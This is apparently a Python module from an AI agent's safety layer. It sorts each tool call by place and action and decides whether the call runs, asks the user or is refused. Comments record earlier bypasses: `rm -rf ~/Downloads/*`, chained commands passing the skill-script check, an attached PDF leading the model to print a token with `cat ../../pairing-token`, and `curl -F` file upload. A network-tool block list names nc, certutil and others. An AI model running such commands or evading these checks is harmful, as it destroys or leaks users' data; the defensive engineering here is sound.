"""The permission grid: where a call works, what it does, and whether it asks.

Every tool call, Atlas's own, the harness's, the shell's and MCP's, is
described the same way, as (place, action) pairs, and each pair is looked up
in the grid of the current mode:

    zone        workspace (this chat's folder), folders (Settings > Access),
                elsewhere, system (Windows, Program Files, a drive root)
                -- Atlas's own files are the floor, refused before this
    action      read < create < change < delete; run (a command that is not
                a plain read or write)
    mode        look (read only), ask (the default), work (changes in the
                folders without asking; deleting still asks)

A verdict is `run`, `ask` or `refuse`. Two rules hold in every mode: a delete
outside the workspace asks, and once the chat has read outside content (a web
page, a downloaded PDF, an untrusted MCP tool) every run, change and delete,
and every create outside the workspace, asks.

A shell target is placed with `~`, `$HOME` and `%USERPROFILE%` read as the
home folder. One that cannot be placed (another variable, a relative path
after a `cd`) is "elsewhere", so it asks: before this, such targets were
skipped, and `rm -rf ~/Downloads/*` passed every check (decisions.md,
2026-11-05).
"""

from __future__ import annotations

import re
from dataclasses import dataclass, replace
from pathlib import Path
from typing import Any

from agent.platform.winpaths import expand_workspace, windows_path
from agent.safety.call_paths import (
    _IMAGE,
    DESTINATION_TOOLS,
    TOOL_ACTIONS,
    _shell_paths,
    _strings,
    _trim,
    pipeline_inputs,
)
from agent.safety.scope import Scope, _absolute
from agent.safety.shell import _PYTHON, _operands, classify
from agent.tools.documents.references import referenced

ACTIONS = ("read", "create", "change", "delete", "run")
MODES = ("look", "ask", "work")

R, A, X = "run", "ask", "refuse"
#: mode -> zone -> verdict per action, in ACTIONS order.
GRID: dict[str, dict[str, tuple[str, str, str, str, str]]] = {
    "look": {"workspace": (R, R, R, R, X), "folders": (R, X, X, X, X),
             "elsewhere": (A, X, X, X, X), "system": (A, X, X, X, X), "upload": (R, X, X, X, X)},
    "ask": {"workspace": (R, R, R, R, A), "folders": (R, R, A, A, A),
            "elsewhere": (A, A, A, A, A), "system": (A, X, X, X, X), "upload": (R, R, A, A, A)},
    "work": {"workspace": (R, R, R, R, R), "folders": (R, R, R, A, R),
             "elsewhere": (A, A, A, A, A), "system": (A, X, X, X, X), "upload": (R, R, A, A, R)},
}
#: "upload" is a file the user attached, replaced or deleted by anything but the tools
#: made to edit a document in place (below): it asks in every mode. A script the model
#: wrote saved CSV text over an uploaded CSV (2026-11-12); the user's own copy elsewhere
#: was safe, the one the chat was working from was not.
EDITS_IN_PLACE = {"edit_docx", "edit_xlsx"}


_HOME_FORMS = re.compile(r"^(?:~|\$HOME|\$\{HOME\}|%USERPROFILE%|\$USERPROFILE|\$\{USERPROFILE\})(?=$|[/\\])")
_SKILLS_VAR = re.compile(r"\$\{?ATLAS_SKILLS\}?(?=$|[/\\])")
_URL = re.compile(r"^[A-Za-z][\w+.-]*://")
#: Programs whose first operand is a pattern or a script, not a file.
_PATTERN_FIRST = {"grep", "egrep", "fgrep", "rg", "sed", "awk", "gawk", "jq"}
#: Programs that send or fetch over the network.
_NETWORK = {"curl", "wget", "scp", "sftp", "ftp", "ssh", "rsync", "nc", "ncat", "netcat", "telnet",
            "invoke-webrequest", "invoke-restmethod", "iwr", "irm", "certutil", "bitsadmin"}
#: Programs whose arguments are words, not files.
_NO_FILES = {"echo", "printf", "expr", "seq", "sleep", "true", "false", "basename", "dirname"}


@dataclass(frozen=True)
class Effect:
    """One thing a call does: an action at a place (None: no path, the workspace)."""

    action: str
    path: Path | None = None
    #: What the user is shown on a card, e.g. the command.
    what: str = ""
    #: It changes or deletes a file the user attached (the "upload" zone).
    upload: bool = False
    #: A command that talks to the network: it asks in every mode, as "elsewhere" does.
    outbound: bool = False


def zone(path: Path | None, scope: Scope, action: str = "read") -> str:
    """Where a placed path is. Atlas's own files never get here (the floor).
    The readable roots (the skills, the Python install) are folders for reading only."""
    if path is None:
        return "workspace"
    target = _absolute(path)
    if _within(target, scope.workspace):
        return "workspace"
    if any(_within(target, f) for f in [*scope.folders, *(scope.readable if action == "read" else [])]):
        return "folders"
    return "system" if _system(target) else "elsewhere"


def verdict(mode: str, where: str, action: str) -> str:
    return GRID.get(mode, GRID["ask"])[where][ACTIONS.index(action)]


def replace_card(args: dict[str, Any]) -> str:
    """What a replace_in_doc call does, for its approval card."""
    files, old, new = args.get("files"), args.get("old"), args.get("new")
    names = ", ".join(Path(str(f)).name for f in files[:6]) if isinstance(files, list) else str(files)
    words = ("; ".join(f'"{a}" -> "{b}"' for a, b in list(zip(old, new, strict=False))[:6])
             if isinstance(old, list) and isinstance(new, list) else f"{old} -> {new}")
    return f"change words in {names}: {words}"[:400]


def effects(name: str, args: dict[str, Any], tool: Any, scope: Scope) -> list[Effect]:
    """What a call does, wherever it can be seen. Tools with no file effect
    (calculate, page tools, skills) have none."""
    found = _effects(name, args, tool, scope)
    if name in EDITS_IN_PLACE or not scope.uploads:
        return found
    return [replace(e, upload=True) if e.action in ("change", "delete") and e.path is not None
            and scope.is_upload(e.path) else e for e in found]


def _effects(name: str, args: dict[str, Any], tool: Any, scope: Scope) -> list[Effect]:
    from strands.tools.mcp.mcp_agent_tool import MCPAgentTool

    out: list[Effect] = []
    raw = args.get("path")
    if name in TOOL_ACTIONS and isinstance(raw, str) and raw:
        place = scope.place_new if TOOL_ACTIONS[name] == "create" else scope.place   # as the tool places it
        out.append(Effect(TOOL_ACTIONS[name], place(raw)))
        dest = args.get("destination")
        if name in DESTINATION_TOOLS and isinstance(dest, str) and dest:
            out.append(Effect("create", scope.place(dest)))
    out += [Effect("read", scope.place(f)) for f in pipeline_inputs(name, args)]
    if name == "read_file" and args.get("fields") and isinstance(raw, str) and raw:
        from agent.tools.read_file import fields_output

        out.append(Effect("create", scope.place_new(fields_output(raw))))   # the table it saves
    if name == "replace_in_doc":
        # It makes documents that look like the originals with other words in them. In the workspace
        # that runs unasked; after outside content every change asks, and the card shows the words.
        # Placed in the workspace, where the copies go: with no path it was "elsewhere" and asked every time.
        out.append(Effect("change", scope.workspace / "edited", what=replace_card(args)))
    if name == "run_skill" and isinstance(args.get("args"), list):
        from agent.tools.skills_run import skill_effects

        out += [Effect(action, p) for action, p in skill_effects(args["args"], scope.place_new)]
    if name == "create_file":
        # A file a reference copies from is read (documents/references.py).
        out += [Effect("read", scope.place(f)) for f in referenced(str(args.get("content", "")))]
        for src in _IMAGE.findall(str(args.get("content", ""))):
            src = src.strip().strip("<>")
            if not src.startswith(("asset:", "http://", "https://", "data:")):
                p = Path(windows_path(src)) if src.startswith("/") else Path(src)
                out.append(Effect("read", p if p.is_absolute() else scope.workspace / p))
    if name == "shell":
        out += _shell(str(args.get("command", "")), scope)
    elif isinstance(tool, MCPAgentTool):
        notes = getattr(tool.mcp_tool, "annotations", None)
        action = ("read" if getattr(notes, "read_only_hint", False)
                  else "delete" if getattr(notes, "destructive_hint", False) else "change")
        for value in _strings(args):
            if re.match(r"^(?:[A-Za-z]:[/\\]|/[A-Za-z]/)", value):
                out.append(Effect(action, Path(windows_path(value))))
    return out


def _redirect(e: Any) -> bool:
    return "<" in e.program or ">" in e.program


def _skill_script(parsed: Any, scope: Scope) -> bool:
    """Whether the command is one skill script and nothing else: a single simple
    command (no `;`, `&&`, pipe or `$(...)`), python, its script inside
    `skills/<skill>/scripts/`. It was a test of how the command starts, so
    `python "$ATLAS_SKILLS/x.py"; python -c ...` and `$ATLAS_SKILLS/../..` ran
    whatever followed without asking (2026-11-12)."""
    commands = [e for e in parsed.effects if not _redirect(e)]
    skills = scope.protected.skills if scope.protected else None
    if not parsed.parsed or len(commands) != 1 or skills is None:
        return False
    e = commands[0]
    if not _PYTHON.match(e.program) or not e.args or e.args[0].startswith("-"):
        return False
    placed = _place_named(e.args[0], scope, scope.workspace)
    if not placed or placed[0] is None:
        return False
    script, root = _absolute(placed[0]), _absolute(skills)
    if not _within(script, root):
        return False
    inner = script.relative_to(root).parts
    return len(inner) == 3 and inner[1] == "scripts" and script.suffix == ".py"


def _pathlike(word: str) -> bool:
    """Whether an argument could name a file outside the folder the command runs in.
    A bare name is in that folder, so it is not placed."""
    return bool(word) and not _URL.match(word) and (
        "/" in word or "\\" in word or word.startswith(("~", "$", "%", "..")))


def _place_named(raw: str, scope: Scope, cwd: Path | None) -> list[Path | None]:
    """Where a path a command names is. None: it cannot be placed (a variable, or
    after a `cd` that cannot be followed), which asks. Empty: not a file to check."""
    raw = expand_workspace(raw.strip("\"'"), scope.workspace)
    skills = scope.protected.skills if scope.protected else None
    if skills is not None:
        raw = _SKILLS_VAR.sub(lambda _m: Path(skills).as_posix(), raw)
    raw = _HOME_FORMS.sub(lambda _m: Path.home().as_posix(), raw)
    if "$" in raw or "%" in raw or raw.startswith("~"):
        return [None]
    if re.match(r"^(?:/[A-Za-z]/|[A-Za-z]:[/\\])", raw):
        return [Path(windows_path(raw))]
    if raw.startswith("/"):
        # Git Bash's own tree (`/tmp`, `/etc`). Also what a pattern looks like
        # (`sed -n '/error/p'`): only a file that is there is one being read.
        mapped = Path(windows_path(raw))
        return [mapped] if mapped.exists() else []
    if cwd is None:
        return [None]
    # After a `cd`, from where it led and from the workspace: a `cd` in a subshell
    # does not move the commands after it, and the stricter place must win.
    return list(dict.fromkeys([cwd / raw, scope.workspace / raw]))


def shell_reads(command: str, scope: Scope) -> list[Path | None]:
    """Every path a shell command names without writing or deleting it, placed from
    where the command runs. Writes and deletes were placed, reads were not: `cat
    ../../pairing-token` from `.data/chats/<id>` ran with no check, and an attached
    PDF had the model print the extension's token that way (2026-11-12)."""
    out: list[Path | None] = []
    cwd: Path | None = scope.workspace
    for e in classify(command).effects:
        if e.kind == "install":
            continue
        if _redirect(e):
            names = list(e.paths) if e.kind == "read" else []
        elif e.program in _NO_FILES:
            names = []
        else:
            names = [a.split("=", 1)[1] for a in e.args if a.startswith("-") and "=" in a]
            operands = _operands(list(e.args))
            names += operands[1:] if e.program in _PATTERN_FIRST else operands
            names = [n for n in names if n not in e.paths]      # its write and delete targets: placed as those
        placed = [p for n in names if _pathlike(n) or e.program == "cd" for p in _place_named(n, scope, cwd)]
        out += placed
        if e.program == "cd":
            first = placed[0] if placed else None
            cwd = first if len(_operands(list(e.args))) == 1 and first is not None else None
    return out


def _shell(command: str, scope: Scope) -> list[Effect]:
    parsed = classify(command)
    after_cd = any(e.program == "cd" for e in parsed.effects)
    out: list[Effect] = []
    skill = _skill_script(parsed, scope)
    # Paths a command names without writing them are read: placed, so Atlas's own
    # files are refused (the floor) and outside the folders asks.
    out += [Effect("read", p, command) for p in shell_reads(command, scope)]
    for e in parsed.effects:
        if e.kind in ("write", "delete"):
            for raw in e.paths:
                target = _place_shell(raw, scope, after_cd)
                action = "delete" if e.kind == "delete" else (
                    "change" if target is not None and target.exists() else "create")
                out.append(Effect(action, target, command))
        elif e.kind == "other" and not skill:
            # Work mode runs commands unasked; one that can send a file out still asks
            # (`curl -F f=@report.docx <url>` ran silently there, 2026-11-12). A script can
            # still open a connection itself: the egress gate (plan, phase 4) is the real fix.
            out.append(Effect("run", None, command, outbound=e.program in _NETWORK))
    # Paths a command only names (cat, a script's input or output) are read, or
    # written by a skill script: placed, so outside the folders asks.
    for raw in _shell_paths(command):
        out.append(Effect("create" if skill else "read", Path(windows_path(_trim(raw))), command))
    return out


def _place_shell(raw: str, scope: Scope, after_cd: bool) -> Path | None:
    """A shell target as a path, or None when it cannot be placed (asks)."""
    raw = expand_workspace(raw.strip("\"'"), scope.workspace)
    raw = _HOME_FORMS.sub(lambda _m: Path.home().as_posix(), raw)
    if "$" in raw or "%" in raw or raw.startswith("~"):
        return None
    if raw.startswith("/") or Path(raw).is_absolute():
        return Path(windows_path(raw))
    return None if after_cd else scope.workspace / raw


def placed_or_elsewhere(effect: Effect, scope: Scope) -> str:
    """The zone, with an unplaceable target as "elsewhere"."""
    if effect.upload:
        return "upload"
    if effect.outbound:
        return "elsewhere"
    if effect.path is None and effect.action != "run":
        return "elsewhere"
    return zone(effect.path, scope, effect.action)


def _within(path: Path, root: Path) -> bool:
    root = _absolute(root)
    return path == root or root in path.parents


def _system(path: Path) -> bool:
    """Windows, Program Files, ProgramData, a drive root itself."""
    if path == Path(path.anchor):
        return True
    top = path.parts[1].lower() if len(path.parts) > 1 else ""
    return top in ("windows", "program files", "program files (x86)", "programdata")


__all__ = ["ACTIONS", "GRID", "MODES", "TOOL_ACTIONS", "Effect", "effects", "placed_or_elsewhere",
           "shell_reads", "verdict", "zone"]
